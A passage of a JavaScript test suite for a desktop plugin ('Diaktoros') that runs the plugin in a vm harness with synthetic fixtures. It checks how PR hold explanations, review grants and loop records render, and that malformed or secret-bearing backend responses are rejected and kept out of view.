// Executable component tests with explicitly synthetic query/SDK fixtures, not live data.
// No dependencies or changes to the production import surface. Run with --experimental-vm-modules.
import assert from 'node:assert/strict'
import { readFile } from 'node:fs/promises'
import vm from 'node:vm'
import test from 'node:test'

const source = await readFile(process.env.DIAKTOROS_PLUGIN_SOURCE || new URL('../desktop/plugin.js', import.meta.url), 'utf8')
// Pinned from real stats.collect with a missing disposable ledger; Python checks equality.
const settingsFixture = JSON.parse(await readFile(new URL('./fixtures/desktop_settings.json', import.meta.url), 'utf8'))
const settingsMixedFixture = JSON.parse(await readFile(new URL('./fixtures/desktop_settings_mixed.json', import.meta.url), 'utf8'))
const settingsAppFixture = JSON.parse(await readFile(new URL('./fixtures/desktop_settings_app.json', import.meta.url), 'utf8'))
const recordsWriterFixture = JSON.parse(await readFile(new URL('./fixtures/desktop_records.json', import.meta.url), 'utf8'))
const holdWriterFixtures = JSON.parse(await readFile(new URL('./fixtures/desktop_hold_explanations.json', import.meta.url), 'utf8'))
const holdWriterFixture = holdWriterFixtures.run_waiting
const missingLedgerPr = JSON.parse(await readFile(new URL('./fixtures/desktop_missing_ledger_pr.json', import.meta.url), 'utf8'))
const noLedgerStats = JSON.parse(await readFile(new URL('./fixtures/desktop_no_ledger_stats.json', import.meta.url), 'utf8'))
// Per window, the full /stats report and /stats?view=turns from one fixed-clock ledger (#3035);
// test_desktop_stats_turns.py checks both against the real views.
const turnsParity = JSON.parse(await readFile(new URL('./fixtures/desktop_stats_turns_parity.json', import.meta.url), 'utf8'))

// One loop of an /overview read, for synthetic fixtures. needs_you defaults to its uncertain run
// count, as the host view derives it; an unavailable or failed loop carries no counts.
function overviewLoop(id, { available = true, error = false, counts = {}, repo = 'fixture/repo' } = {}) {
  const usable = available && !error
  return { id, repo, available, error, counts: usable ? counts : {}, needs_you: usable ? counts.uncertain || 0 : 0 }
}

function overview(...loops) {
  return { loops, read_at: 1800000000 }
}

// GET /setup as desktop_setup.setup_view gives it for a host with no loop (#2967): the
// step list's own keys, the first rung next.
function setupFixture({ next = 'try', loops = [], kept = {}, profiles = {}, withheld = false, finish = null } = {}) {
  // A loop literal says only what its test is about: the finish step's fields default to "lacks nothing".
  loops = loops.map(loop => ({ finish_lacks: [], finish_declined: [], finish_way: '', finish_command: '', ...loop }))
  const ask = (key, question, extra = {}) => ({ key, flag: '--' + key.replace(/_/g, '-'), question,
    why: 'why ' + key, secret: false, optional: false, listed: false, ...extra })
  const last = finish || (next === 'finish' ? 'next' : 'later')
  const states = next === 'try' ? ['check', 'next', 'later', 'later', last, 'other']
    : ['check', 'done', 'done', next === 'fix' ? 'next' : loops.some(l => !l.fixer) ? 'blocked' : 'done', last, 'other']
  const steps = [['preflight', 'Check this host', []],
    ['try', 'See one review', [ask('token', 'GitHub token that can read it', { secret: true }),
      ask('repo', 'Repository, or the address of a pull request'), ask('pr', 'Pull request', { listed: true }),
      ask('reviewer_profile', 'Hermes profile the reviewer runs as', { optional: true })]],
    ['review', 'Install a loop that reviews', [ask('reviewer_token', 'Reviewer token', { secret: true })]],
    ['fix', 'Add a fixer', [ask('fixer_token', 'Fixer token', { secret: true }), ask('fixer_profile', 'Fixer profile')]],
    ['finish', 'Finish the loop', [
      ask('adjudicator_profile', 'Hermes profile the adjudicator runs as', { optional: true, part: 'adjudicator' }),
      ask('triage_profile', 'Hermes profile that reads new issues', { optional: true, part: 'triage' }),
      ask('triage_author', 'GitHub logins whose new issues get labels', { optional: true, part: 'triage' }),
      ask('triage_labels', 'Labels it may apply', { optional: true, part: 'triage' })]],
    ['loop', 'Install a loop', []]]
  return { next, loops, kept, withheld, profiles, steps: steps.map(([key, title, asks], i) =>
    ({ key, title, needs: key === 'loop' ? '' : 'something for ' + key, result: '', verb: 'start', asks, state: states[i] })) }
}

async function harness({ cachedAge = null, queryClient: realQueryClient = null, HealthObserver = null } = {}) {
  const registrations = []
  const queries = {}
  // Opt-in exact keys let selection tests model independent TanStack cache entries.
  // Existing fixtures retain their kind-wide defaults unless that kind is explicitly scoped.
  const keyedQueries = new Map()
  const scopedKinds = new Set()
  const queryReads = []
  const storageWrites = []
  const options = {}
  const calls = []
  const notices = []
  const navigations = []
  const effects = []
  const states = []
  const refs = []
  let refCursor = 0
  const timers = new Map()
  let time = HealthObserver ? Date.now() : 1800000000000
  let elapsed = 0
  let timerId = 0
  let cursor = 0
  let effectCursor = 0
  let mountedId = null
  let currentTree = null
  // Opt-in SDK adapter: the actual mounted Health calls production useHealth;
  // its observer owns fetching/subscription/refetch, rather than extracting options
  // and manually creating an observer after a mock component render.
  let healthObserver = null
  let unsubscribeHealth = null
  let observerRenderQueued = false
  const stopHealthObserver = () => {
    unsubscribeHealth?.()
    unsubscribeHealth = null
    healthObserver = null
  }
  const observerChanged = () => {
    if (observerRenderQueued) return
    observerRenderQueued = true
    queueMicrotask(() => {
      observerRenderQueued = false
      if (mountedId) render(mountedId)
    })
  }
  class FakeDate extends Date {
    constructor(...args) { super(...(args.length ? args : [time])) }
    static now() { return time }
  }
  const setTimeout = (fn, delay) => { const id = ++timerId; timers.set(id, { fn, at: elapsed + delay }); return id }
  const clearTimeout = id => timers.delete(id)
  const cacheRows = []
  const cacheListeners = new Set()
  const disposers = []
  const cache = {
    findAll: ({ queryKey }) => cacheRows.filter(q => queryKey.every((part, i) => q.queryKey[i] === part)),
    subscribe: fn => { cacheListeners.add(fn); return () => cacheListeners.delete(fn) }
  }
  const emit = event => { for (const fn of cacheListeners) fn(event) }
  const store = new Map()
  const focusWrites = []
  let response = {}
  let readError = null
  let readErrorPath = ''
  const good = data => ({ data, dataUpdatedAt: time, isError: false, isFetching: false,
    isLoading: false, refetch: () => calls.push('refetch') })
  queries.loops = good({ loops: [{ id: 'fixture-loop', repo: 'fixture/repo' }] })
  queries.hooks = good({ loop: 'fixture-loop', repo: 'fixture/repo', state: 'armed', eligible: true, confirmation: 'opaque-snapshot', reason: '', read_at: time / 1000 })
  queries.focus = good({ loop: '' })
  queries.now = good({ runs: [], counts: {}, pacing: {} })
  queries.overview = good({ loops: [overviewLoop('fixture-loop')], read_at: time / 1000 })
  queries.stats = good({ turns: {} })
  queries.health = good({ checks: [], counts: {}, offline: true })
  queries.settings = good(structuredClone(settingsFixture))
  queries.setup = good(setupFixture())
  queries.records = good(recordsFixture())
  queries.deps = good(depsFixture())
  if (cachedAge !== null) cacheRows.push({ queryKey: ['diaktoros', 'now', 'seeded'],
    state: { data: queries.now.data, dataUpdatedAt: time - cachedAge, status: 'success' } })
  const element = (type, props, key) => ({ type, props: props || {}, key })
  const ui = name => props => element(name, props)
  const sdk = Object.fromEntries(['Badge', 'Button', 'ConfirmDialog', 'Dialog', 'DialogContent',
    'DialogDescription', 'DialogHeader', 'DialogTitle', 'StatusDot', 'Input'].map(name => [name, ui(name)]))
  Object.assign(sdk, {
    PALETTE_AREA: 'palette', ROUTES_AREA: 'routes', SIDEBAR_NAV_AREA: 'nav', STATUSBAR_AREAS: { right: 'status' },
    host: { notify: n => notices.push(n), navigate: p => navigations.push(p) },
    queryClient: realQueryClient || {
      getQueryCache: () => cache,
      invalidateQueries: args => calls.push(args),
      // The focus handoff the chip writes and the page observes; a real cache write notifies
      // observers, which is what a mounted page re-renders on.
      setQueryData: (key, data) => { queries[key[1]] = good(data); focusWrites.push(data) },
      getQueryData: key => (queries[key[1]] && queries[key[1]].data)
    },
    useQuery: opts => {
      const kind = opts.queryKey[1]
      options[kind] = opts
      queryReads.push(opts)
      if (HealthObserver && kind === 'health') {
        if (!healthObserver) {
          healthObserver = new HealthObserver(realQueryClient, opts)
          unsubscribeHealth = healthObserver.subscribe(observerChanged)
        } else {
          healthObserver.setOptions(opts)
        }
        return healthObserver.getCurrentResult()
      }
      return scopedKinds.has(kind) ? keyedQueries.get(JSON.stringify(opts.queryKey)) || loading() : queries[kind]
    }
  })
  const react = {
    useEffect: (fn, deps) => {
      const index = effectCursor++
      const old = effects[index]
      if (!old || deps.some((value, i) => !Object.is(value, old.deps[i]))) {
        old?.cleanup?.()
        effects[index] = { deps, pending: fn }
      }
    },
    useRef: initial => {
      const index = refCursor++
      if (!(index in refs)) refs[index] = { current: typeof initial === 'function' ? initial() : initial }
      return refs[index]
    },
    useState: initial => {
      const index = cursor++
      // React calls a function initializer; the harness models it so a lazy seed behaves the same.
      if (!(index in states)) states[index] = typeof initial === 'function' ? initial() : initial
      return [states[index], value => {
        states[index] = typeof value === 'function' ? value(states[index]) : value
        if (mountedId) render(mountedId)
      }]
    }
  }
  // The page's one use of a browser global: the clipboard its copy buttons write to (#2967).
  const copies = []
  let clipboard = { writeText: text => { copies.push(text); return Promise.resolve() } }
  const context = vm.createContext({ console, Date: FakeDate, performance: { now: () => elapsed }, Promise, Error, setTimeout, clearTimeout,
    navigator: { get clipboard() { return clipboard } } })
  const module = new vm.SourceTextModule(source, { context })
  await module.link(specifier => {
    const values = specifier === '@hermes/plugin-sdk' ? sdk : specifier === 'react' ? react : { jsx: element, jsxs: element }
    return new vm.SyntheticModule(Object.keys(values), function () {
      for (const [key, value] of Object.entries(values)) this.setExport(key, value)
    }, { context })
  })
  await module.evaluate()
  // The page's one write (#371) is recorded on its own list, with its options, so a test can
  // assert the exact payload and that a refusal never turns into a visible success.
  const actionCalls = []
  let actionResult = () => Promise.reject(new Error('fixture action not configured'))
  const hookCalls = []
  let hookResult = () => Promise.reject(new Error('fixture hook result not configured'))
  const setupCalls = []
  const answers = new Map()        // path -> a function of the request, for a page that asks several
  const asked = []
  const retryCalls = []
  let retryResult = { ok: false, error: new Error('fixture retry not configured') }
  const sockets = []
  const pluginContext = {
    socket: (path, callback) => {
      const socket = { path, callback, closed: 0 }
      sockets.push(socket)
      return () => { socket.closed++ }
    },
    rest: (path, opts) => {
      if (path === '/actions' && opts?.method === 'POST') { actionCalls.push(opts); return actionResult() }
      if (path === '/hooks' && opts?.method === 'POST') { hookCalls.push(opts); return hookResult() }
      if (path === '/setup/command') setupCalls.push(opts)
      if (answers.has(path)) { asked.push({ path, ...opts }); return answers.get(path)(opts) }
      if (path === '/retry') {
        retryCalls.push(opts || {})
        return retryResult.ok ? Promise.resolve(retryResult.data) : Promise.reject(retryResult.error)
      }
      calls.push(path)
      return readError && path.includes(readErrorPath) ? Promise.reject(readError)
        : Promise.resolve(response)
    },
    storage: { get: key => store.get(key), set: (key, value) => { storageWrites.push({ key, value }); store.set(key, value) } },
    onDispose: fn => disposers.push(fn), registerMany: rows => registrations.push(...rows)
  }
  module.namespace.default.register(pluginContext)
  const resolve = node => {
    if (Array.isArray(node)) return node.flatMap(resolve)
    if (node == null || node === false) return []
    if (typeof node !== 'object') return [node]
    if (typeof node.type === 'function') return resolve(node.type(node.props))
    return [{ ...node, children: resolve(node.props.children) }]
  }
  const render = id => {
    if (mountedId !== id) {
      effects.forEach(effect => effect.cleanup?.())
      effects.length = 0
      states.length = 0
      refs.length = 0
    }
    mountedId = id
    cursor = 0
    effectCursor = 0
    refCursor = 0
    currentTree = resolve(registrations.find(r => r.id === id).render())
    effects.forEach(effect => {
      if (effect.pending) {
        const fn = effect.pending
        effect.pending = null
        effect.cleanup = fn()
      }
    })
    return currentTree
  }
  const flatten = nodes => nodes.flatMap(n => typeof n === 'object' ? [n, ...flatten(n.children)] : [n])
  const text = tree => flatten(tree).filter(n => typeof n !== 'object').join(' ')
  const buttons = tree => flatten(tree).filter(n => n.type === 'Button' || n.type === 'button')
  const fail = data => ({ ...good(data), isError: true, error: new Error('fixture backend offline') })
  const loading = () => ({ ...good(undefined), isLoading: true, isFetching: true })
  return { queries, options, calls, notices, navigations, store, good, fail, loading,
    registrations, queryReads, storageWrites, sockets, disposers,
    registerAgain: () => module.namespace.default.register(pluginContext),
    queryFor: (key, query) => { scopedKinds.add(key[1]); keyedQueries.set(JSON.stringify(key), query) },
    actionCalls, actionResult: fn => { actionResult = fn },
    hookCalls, hookResult: fn => { hookResult = fn },
    setupCalls, asked, answer: (path, fn) => { answers.set(path, fn) }, copies, clipboard: value => { clipboard = value }, retryCalls, retryAnswer: data => { retryResult = { ok: true, data } },
    retryFails: error => { retryResult = { ok: false, error } },
    render, text, buttons, flatten, respond: value => { response = value; readError = null },
    readFails: (path, error = new Error('private transport fixture')) => { readErrorPath = path; readError = error },
    tree: () => currentTree, timerCount: () => timers.size,
    detail: () => registrations.find(r => r.id === 'open').data.detail(),
    cacheRead: (data = queries.now.data, row = cacheRows[0]) => {
      if (!row) { row = { queryKey: ['diaktoros', 'now', 'fixture-loop'], state: {} }; cacheRows.push(row); emit({ type: 'added', query: row }) }
      row.state = { data, dataUpdatedAt: time, status: 'success' }
      emit({ type: 'updated', action: { type: 'success' }, query: row })
      return row
    },
    overviewRead: (data = queries.overview.data, row = cacheRows.find(r => r.queryKey[1] === 'overview')) => {
      if (!row) { row = { queryKey: ['diaktoros', 'overview'], state: {} }; cacheRows.push(row); emit({ type: 'added', query: row }) }
      row.state = { data, dataUpdatedAt: time, status: 'success' }
      emit({ type: 'updated', action: { type: 'success' }, query: row })
      return row
    },
    emit, listenerCount: () => cacheListeners.size,
    focusWrites: () => focusWrites,
    pendingTimers: () => [...timers.values()].filter(timer => timer.at - elapsed === 60000).map(timer => timer.fn),
    healthResult: () => healthObserver?.getCurrentResult(),
    dispose: () => { stopHealthObserver(); effects.forEach(effect => effect.cleanup?.()); mountedId = null; disposers.forEach(fn => fn()) },
    unmount: () => { stopHealthObserver(); effects.forEach(effect => effect.cleanup?.()); mountedId = null },
    moveWall: ms => { time += ms },
    advance: (ms, wallMs = ms) => {
      elapsed += ms
      time += wallMs
      for (const [id, timer] of [...timers]) {
        if (timer.at <= elapsed) { timers.delete(id); timer.fn() }
      }
    } }
}


async function holdDrawer(loop = 'fixture-loop') {
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id: loop, repo: loop === 'widgets' ? 'owner/widgets' : 'fixture/repo' }] })
  h.queries.now = h.good({ runs: [{ pr: 7, seat: 'reviewer', head: 'aaaaaaa', state: 'waiting', why: 'waiting' }],
    counts: { waiting: 1 }, pacing: {}, available: true })
  const data = { repo: 'fixture/repo', loop, pr: 7, cap: 3, ledger_available: true,
    stuck: [{ seat: 'reviewer', head: 'aaaaaaa', state: 'waiting', since: 1, next: 'Legacy host guidance.',
      explanation: structuredClone(holdWriterFixture) }], turns: [], verdicts: {}, rulings: [], breach: null,
    findings: [], decisions: [], turns_total: 0, rulings_total: 0, read_at: 1800000000 }
  h.queries.pr = h.good(data)
  h.render('page')
  h.buttons(h.tree()).find(n => h.text([n]).includes('#7')).props.onClick()
  h.render('page')
  return { h, data }
}

test('hold contract: actual backend fixture renders unchanged without granting an action', async () => {
  const { h, data } = await holdDrawer()
  assert.ok(h.text(h.tree()).includes(holdWriterFixture.text))
  assert.match(h.text(h.tree()), /Ledger only \(partial\)/)
  h.respond(data)
  assert.equal(await h.options.pr.queryFn(), data)
  for (const explanation of Object.values(holdWriterFixtures)) {
    const next = structuredClone(data); next.stuck[0].explanation = explanation
    h.respond(next); assert.equal(await h.options.pr.queryFn(), next)
    h.queries.pr = h.good(next); h.render('page')
    assert.ok(h.text(h.tree()).includes(explanation.text))
  }
  assert.equal(h.calls.at(-1), '/pr?pr=7&loop=fixture-loop')
  assert.equal(h.retryCalls.length, 0)
  const dialog = [h.flatten(h.tree()).find(n => n.type === 'Dialog')]
  assert.equal(h.buttons(dialog).filter(n => h.text([n]) === 'Retry').length, 0)
  h.dispose()
})

test('hold contract: malformed nested provenance identity actions and secret prose are rejected before cache', async () => {
  const { h, data } = await holdDrawer()
  for (const mutate of [e => { e.schema = 2 }, e => { e.reason_code = 'ci_passed' },
    e => { e.run_id = '/home/private ghp_secret' }, e => { e.head = 'b'.repeat(40) },
    e => { e.evidence_source = 'live_github' }, e => { e.completeness = 'complete' },
    e => { e.waiting_for = '/private/token' }, e => { e.automatic_resume = 'yes' },
    e => { e.next_eligible_start = -1 }, e => { e.next_eligible_start = NaN },
    e => { e.next_eligible_start = true }, e => { e.operator_action = 'retry' },
    e => { e.text = '/home/private ghp_secret' }, e => { e.extra = 'secret' }]) {
    const broken = structuredClone(data); mutate(broken.stuck[0].explanation); h.respond(broken)
    await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  }
  h.dispose()
})

// #2607: a granted PR's drawer names the grant and its grantor; an ungranted PR's says nothing of
// one, and a grant whose names or head are of another shape never reaches the cache.
test('pr drawer: a review grant names its grantor, an ungranted PR has none, a bad grant is refused', async () => {
  const { h, data } = await holdDrawer()
  const grant = { by: 'maint-human', author: 'outside-dev', head: 'abcdef1', at: '2026-12-13T10:00:00Z' }
  const granted = { ...structuredClone(data), grant }
  h.respond(granted); assert.equal(await h.options.pr.queryFn(), granted)
  h.queries.pr = h.good(granted); h.render('page')
  const drawer = () => h.text(h.flatten(h.tree()).filter(node => node.type === 'Dialog'))
  assert.match(drawer(), /Under a review grant from maint-human: outside-dev's PR, granted at abcdef1 on 2026-12-13T10:00:00Z\. Served as review-only; the host never pushes to it\./)
  for (const none of [null, undefined]) {
    const plain = { ...structuredClone(data), grant: none }
    h.respond(plain); assert.equal(await h.options.pr.queryFn(), plain)
    h.queries.pr = h.good(plain); h.render('page')
    assert.doesNotMatch(drawer(), /review grant/)
  }
  const withheld = { ...structuredClone(data), grant: { by: '', author: '', head: '', at: '' } }
  h.queries.pr = h.good(withheld); h.render('page')
  assert.match(drawer(), /Under a review grant from a maintainer: its author's PR, granted at an unknown head\./)
  for (const bad of [{ ...grant, by: 'ghp_x y' }, { ...grant, author: '/home/me' }, { ...grant, head: 'b'.repeat(40) },
    { ...grant, at: 'yesterday' }, { ...grant, by: 7 }, 'granted', []]) {
    h.respond({ ...structuredClone(data), grant: bad })
    await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  }
  h.dispose()
})

// #674: the host's structured ledger holds (CI, provider window, daily cap) keep one pairing each.
// A bounded CI wait is after_event_or_timeout; a red head's hold, and a fixer's red head whose
// turn order alone is bounded, are after_event (#2398 F3).
test('hold contract: structured policy holds render with their own wait, resume and recheck pairing', async () => {
  const { h, data } = await holdDrawer()
  assert.equal(holdWriterFixtures.ci_wait.automatic_resume, 'after_event_or_timeout')
  assert.equal(holdWriterFixtures.ci_failed_wait.automatic_resume, 'after_event')
  assert.equal(holdWriterFixtures.ci_fixer_first_wait.automatic_resume, 'after_event')
  for (const name of ['ci_wait', 'ci_fixer_first_wait', 'ci_failed_wait', 'provider_window', 'daily_cap']) {
    const next = structuredClone(data); next.stuck[0].explanation = structuredClone(holdWriterFixtures[name])
    h.respond(next); assert.equal(await h.options.pr.queryFn(), next)
    h.queries.pr = h.good(next); h.render('page')
    assert.ok(h.text(h.tree()).includes(holdWriterFixtures[name].text))
  }
  for (const [name, mutate] of [
    ['provider_window', e => { e.automatic_resume = 'unknown' }],
    ['provider_window', e => { e.waiting_for = 'host_recheck' }],
    ['daily_cap', e => { e.automatic_resume = 'after_event' }],
    ['daily_cap', e => { e.reason_code = 'provider_window' }],
    ['ci_wait', e => { e.waiting_for = 'daily_cap_reset' }],
    ['ci_wait', e => { e.automatic_resume = 'after_event' }],
    ['ci_wait', e => { e.text = e.text.replace(', but failed required checks can still hold it after that, with no time limit', '') }],
    ['ci_fixer_first_wait', e => { e.automatic_resume = 'after_event_or_timeout' }],
    ['ci_fixer_first_wait', e => { e.reason_code = 'ci_failed_wait' }],
    ['ci_fixer_first_wait', e => { e.text = e.text.replace('; the failed checks still hold it after that, with no time limit', '') }],
    ['ci_failed_wait', e => { e.automatic_resume = 'after_event_or_timeout' }],
    ['ci_failed_wait', e => { e.reason_code = 'ci_wait' }],
    ['ci_failed_wait', e => { e.waiting_for = 'ci_checks_or_new_head' }],
    ['ci_wait', e => { e.text = e.text.replace('CI checks to settle or a new head', 'ci checks or new head') }],
    ['external_write_guard', e => { e.automatic_resume = 'after_recorded_time' }],
    ['external_write_guard', e => { e.next_eligible_start = 1234 }],
    ['run_failed', e => { e.waiting_for = 'ci_checks_or_new_head' }]]) {
    const broken = structuredClone(data); broken.stuck[0].explanation = structuredClone(holdWriterFixtures[name])
    mutate(broken.stuck[0].explanation); h.respond(broken)
    await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  }
  assert.equal(h.retryCalls.length, 0)
  const dialog = [h.flatten(h.tree()).find(n => n.type === 'Dialog')]
  assert.equal(h.buttons(dialog).filter(n => h.text([n]) === 'Retry').length, 0)
  h.dispose()
})

test('drawer: a validation-rejected /pr response is not reported as the backend not answering (#1162)', async () => {
  const { h, data } = await holdDrawer()
  const broken = structuredClone(data); broken.stuck[0].explanation.text = '/home/private ghp_secret'; h.respond(broken)
  // The real read path: the backend answered, validation refused it, and the drawer renders that error.
  const rejected = await h.options.pr.queryFn().then(() => null, error => error)
  assert.equal(rejected.code, 'INVALID_RESPONSE')
  h.queries.pr = { ...h.fail(undefined), error: rejected }; h.render('page')
  const text = h.text(h.tree())
  assert.match(text, /Backend response could not be verified/)
  assert.match(text, /answered, but the response was rejected by validation/)
  assert.doesNotMatch(text, /did not answer/)
  assert.doesNotMatch(text, /\/home\/private|ghp_secret/)
  // A transport failure still says nothing was received, and still shows none of the error's text.
  h.queries.pr = { ...h.fail(undefined), error: new Error('/home/private ghp_secret') }; h.render('page')
  assert.match(h.text(h.tree()), /Backend read failed.*the loop backend did not answer/)
  assert.doesNotMatch(h.text(h.tree()), /rejected by validation|\/home\/private|ghp_secret/)
  h.dispose()
})

test('PR truth: null explanation head cannot bind a valid parent; unknown parent stays visible unavailable', async () => {
  const { h, data } = await holdDrawer()
  const broken = structuredClone(data); broken.stuck[0].explanation.head = null; h.respond(broken)
  await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  broken.stuck[0].head = ''; h.respond(broken)
  const admitted = await h.options.pr.queryFn()
  h.queries.pr = h.good(admitted); h.render('page')
  assert.match(h.text(h.tree()), /Shared explanation unavailable \(recorded head unavailable\)/)
  assert.match(h.text(h.tree()), /Legacy host guidance/)
  assert.doesNotMatch(h.text(h.tree()), /Recorded run is waiting/)
  h.dispose()
})

test('PR truth: required ledger availability distinguishes unavailable and verified empty through query and render', async () => {
  // This exact payload is checked against the production ASGI route over a genuinely missing file.
  const missing = (await holdDrawer('widgets')).h
  missing.respond(missingLedgerPr)
  missing.queries.pr = missing.good(await missing.options.pr.queryFn()); missing.render('page')
  assert.match(missing.text(missing.tree()), /Run ledger unavailable/)
  assert.doesNotMatch(missing.text(missing.tree()), /No run on this PR is waiting on anything/)
  missing.dispose()
  const { h, data } = await holdDrawer()
  const empty = { ...data, stuck: [], turns_total: 0, rulings_total: 0 }
  for (const available of [false, true]) {
    const payload = { ...empty, ledger_available: available }; h.respond(payload)
    h.queries.pr = h.good(await h.options.pr.queryFn()); h.render('page')
    const text = h.text(h.tree())
    assert.equal(text.includes('No run on this PR is waiting on anything.'), available)
    assert.equal(text.includes('No turn recorded for this PR.'), available)
    assert.equal(text.includes('No reviewer verdict recorded for this PR.'), available)
    assert.equal(text.includes('Run ledger unavailable'), !available)
  }
  for (const flag of [undefined, null, 0, 'true']) {
    h.respond({ ...empty, ledger_available: flag })
    await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  }
  for (const mutate of [d => { d.turns = [null] }, d => { d.rulings = [null] },
    d => { d.turns_total = -1 }, d => { d.verdicts = { APPROVED: -1 } },
    d => { d.stuck = [null] }, d => { d.loop = 'another-loop' }, d => { d.pr = 8 }]) {
    const broken = structuredClone(empty); mutate(broken); h.respond(broken)
    await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  }
  h.respond({ ...data, ledger_available: false })
  await assert.rejects(h.options.pr.queryFn(), /Invalid pr response/)
  h.queries.pr = { ...h.fail(empty), error: new Error('/private ghp_secret') }; h.render('page')
  assert.match(h.text(h.tree()), /stale/i)
  assert.doesNotMatch(h.text(h.tree()), /\/private|ghp_secret/)
  h.dispose()
})

test('hold contract: retained stale and legacy unknown stay explicit with no transport text', async () => {
  const { h, data } = await holdDrawer()
  h.queries.pr = { ...h.good(data), dataUpdatedAt: 1 }
  h.render('page')
  assert.match(h.text(h.tree()), /stale.*PR ledger explanation/i)
  assert.ok(h.text(h.tree()).includes(holdWriterFixture.text))
  h.queries.pr = { ...h.fail(data), error: new Error('/home/private ghp_secret') }
  h.render('page')
  assert.match(h.text(h.tree()), /stale/i)
  assert.doesNotMatch(h.text(h.tree()), /home\/private|ghp_secret/)
  const legacy = structuredClone(data); delete legacy.stuck[0].explanation
  h.queries.pr = h.good(legacy); h.respond(legacy); await h.options.pr.queryFn(); h.render('page')
  assert.match(h.text(h.tree()), /Shared explanation unavailable \(older backend\)/)
  h.dispose(); assert.equal(h.timerCount(), 0)
})

function recordsFixture() { return structuredClone(recordsWriterFixture) }
// The /deps shape desktop_api.deps_view returns (#1301): rows from issue_deps.row, bounded.
function depsFixture(extra = {}) {
  return { loop: 'fixture-loop', repo: 'fixture/repo', available: true, total: 3, read_at: 1800000000, deps: [
    { issue: 12, on: 5, state: 'waiting', why: '#5 is still open', by: 'operator', at: '2026-11-01T10:00:00Z' },
    { issue: 12, on: 6, state: 'met', why: "#6's fix PR #9 merged into main", by: 'desktop', at: '2026-11-02T10:00:00Z' },
    { issue: 13, on: 5, state: 'unknown', why: '#5 could not be read', by: null, at: null }],
    waivers_available: true, waivers_total: 1, waivers: [{ issue: 14, on: 5, by: 'desktop', at: '2026-11-03T10:00:00Z' }], ...extra }
}

const recordsRegion = h => [h.flatten(h.tree()).find(n => n.props?.['aria-label'] === 'Local loop records')].filter(Boolean)
test('records: selected local history distinguishes failures, audit attempts and remembered CI', async () => {
  const h = await harness(); h.queries.records = h.good(recordsFixture()); h.render('page')
  const region = recordsRegion(h); assert.ok(region)
  const text = h.text(region)
  for (const re of [/fixture-loop/, /Unresolved gate failures/, /not quiet gate declines/, /timeout/, /#651/, /Broker write audit/, /attempt.*unknown/, /not a complete authorization-decision log/, /Last recorded green/, /Last red notice/, /Required checks.*tests/, /not current main CI/]) assert.match(text, re)
  assert.equal(h.options.records.refetchInterval, 30000)
  assert.equal(h.options.records.staleTime, 30000)
  assert.equal(h.options.records.queryKey[2], 'fixture-loop')
  // A verified read is a quiet line: no Retry until the read fails or goes stale.
  assert.equal(h.buttons(region).length, 0)
  h.respond(recordsFixture()); await h.options.records.queryFn()
  assert.equal(h.calls.at(-1), '/records?loop=fixture-loop')
  h.dispose()
})

test('records: nested malformed and wrong-loop responses never enter the cache', async () => {
  const h = await harness(); h.queries.records = h.good(recordsFixture()); h.render('page')
  for (const mutate of [d => { d.loop = 'other' }, d => { d.failures.items = [null] },
    d => { d.broker.items[0].at = -1 }, d => { d.main_ci.items[0].required_checks = [null] },
    d => { d.failures.status = 'missing' }, d => { d.main_ci.items[0].green = '/private/token' },
    d => { d.failures.items[0].attempts = true }, d => { d.broker.items[0].outcome = 'allowed' },
    d => { d.failures.reason = '/home/private ghp_secret' },
    d => { d.main_ci.items[0].green = ''; d.main_ci.items[0].notified = '' }]) {
    const data = recordsFixture(); mutate(data); h.respond(data)
    await assert.rejects(h.options.records.queryFn(), /Invalid records response/)
  }
  h.dispose()
})

test('records: missing unreadable empty and retained stale are distinct without transport details', async () => {
  const h = await harness(); const d = recordsFixture()
  d.failures = { status: 'available', reason: 'recorded', items: [] }
  d.broker = { status: 'missing', reason: 'not_recorded', items: [] }
  d.main_ci = { status: 'unreadable', reason: 'malformed', items: [] }
  h.queries.records = h.good(d); h.render('page')
  let text = h.text(recordsRegion(h))
  for (const re of [/No unresolved failures in the read stores/, /Missing.*not recorded/, /Unreadable.*malformed/]) assert.match(text, re)
  h.advance(60000, -3600000)
  assert.match(h.text(recordsRegion(h)), /stale/i)
  h.queries.records = { ...h.fail(d), error: new Error('/home/private ghp_secret') }; h.render('page')
  assert.doesNotMatch(h.text(recordsRegion(h)), /home\/private|ghp_secret/)
  h.queries.records = { ...h.fail(undefined), error: new Error('/private/token') }; h.render('page')
  assert.match(h.text(recordsRegion(h)), /unavailable/i)
  h.dispose(); assert.equal(h.timerCount(), 0)
})

test('records: first displayed loop survives reorder removal and unreadability', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
  h.render('page')
  h.queries.loops = h.good({ loops: [{ id: 'other-loop' }, { id: 'fixture-loop' }] }); h.render('page')
  assert.equal(h.options.records.queryKey[2], 'fixture-loop')
  h.queries.loops = h.good({ loops: [{ id: 'other-loop' }] }); h.render('page')
  assert.equal(h.options.records.queryKey[2], 'fixture-loop')
  assert.equal(h.options.records.enabled, false)
  assert.match(h.text(recordsRegion(h)), /Selected loop is not readable.*records not read/)
  assert.doesNotMatch(h.text(recordsRegion(h)), /timeout/)
  h.queries.loops = h.good({ loops: [{ id: 'fixture-loop', unreadable: true }, { id: 'other-loop' }] }); h.render('page')
  assert.equal(h.options.records.queryKey[2], 'fixture-loop')
  assert.equal(h.options.records.enabled, false)
  h.dispose()
})

test('records: reconciled unchanged is retained as a known audit outcome', async () => {
  const h = await harness(); h.render('page')
  const d = recordsFixture(); d.broker.items[0].phase = 'reconciled'; d.broker.items[0].outcome = 'unchanged'
  h.respond(d); h.queries.records = h.good(await h.options.records.queryFn()); h.render('page')
  assert.match(h.text(recordsRegion(h)), /reconciled.*unchanged/)
  h.dispose()
})

test('records: a host base merge into a behind PR and a reader filing name their audit roles', async () => {
  const h = await harness(); h.render('page')
  const d = recordsFixture(); const row = d.broker.items[0]
  d.broker.items = [{ ...row, role: 'update_behind', operation: 'update_branch', phase: 'reconciled', outcome: 'published' },
    { ...row, role: 'reader', operation: 'unknown', phase: 'recorded', outcome: 'recorded' }]
